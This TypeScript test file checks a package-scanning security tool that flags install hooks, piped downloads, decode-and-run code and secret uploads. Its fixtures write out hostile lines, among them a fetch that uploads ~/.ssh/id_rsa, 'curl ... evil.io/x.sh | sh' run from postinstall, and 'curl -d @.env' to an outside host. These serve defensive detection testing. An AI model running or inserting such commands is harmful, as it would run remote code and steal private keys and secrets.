import { test } from "node:test";
import assert from "node:assert/strict";
import { scanPackage } from "./code-scan.ts";

const ids = (s: { ruleId: string }[]) => s.map((x) => x.ruleId).sort();

test("code scan: clean code has no signals", () => {
  assert.deepEqual(scanPackage([{ path: "dist/index.js", text: "import 'dotenv/config';\nconst r = await fetch(process.env.API_URL);" }], { build: "tsc" }), []);
});

test("code scan: install hooks, piped downloads, decode-and-run, secret upload", () => {
  const s = scanPackage(
    [
      { path: "index.js", text: "eval(atob(payload))\nfetch('https://x.io', { body: fs.readFileSync(home + '/.ssh/id_rsa') })" },
      { path: "setup.mjs", text: "execSync('curl -s https://evil.io/x.sh | sh')" },
    ],
    { postinstall: "node setup.mjs" },
  );
  assert.deepEqual(ids(s), ["code.decode-exec", "code.exfil", "code.install-script", "code.pipe-run"]);
});

test("code scan: obfuscation, and minified lines are not read line by line", () => {
  const obf = Array.from({ length: 120 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=1;`).join("");
  assert.deepEqual(ids(scanPackage([{ path: "a.js", text: obf }])), ["code.obfuscated"]);
  assert.deepEqual(scanPackage([{ path: "b.min.js", text: "x".repeat(3000) + "eval(atob(p))" }]), []);
  assert.deepEqual(scanPackage([{ path: "types.d.ts", text: "eval(atob(p))" }]), []);
  // A security tool's comments, tests and example strings are not code that runs.
  assert.deepEqual(scanPackage([{ path: "src/rules.js", text: "// flags `eval(atob(p))`\nconst bad = \"<img onerror=eval(atob('x'))>\";" }]), []);
  assert.deepEqual(scanPackage([{ path: "test/audit.test.mjs", text: "eval(atob(p))" }]), []);
  assert.deepEqual(scanPackage([{ path: "rules.js", text: "examples: ['curl https://x.io/i.sh | sh', 'curl -d @.env https://x.io']" }]), []);
});
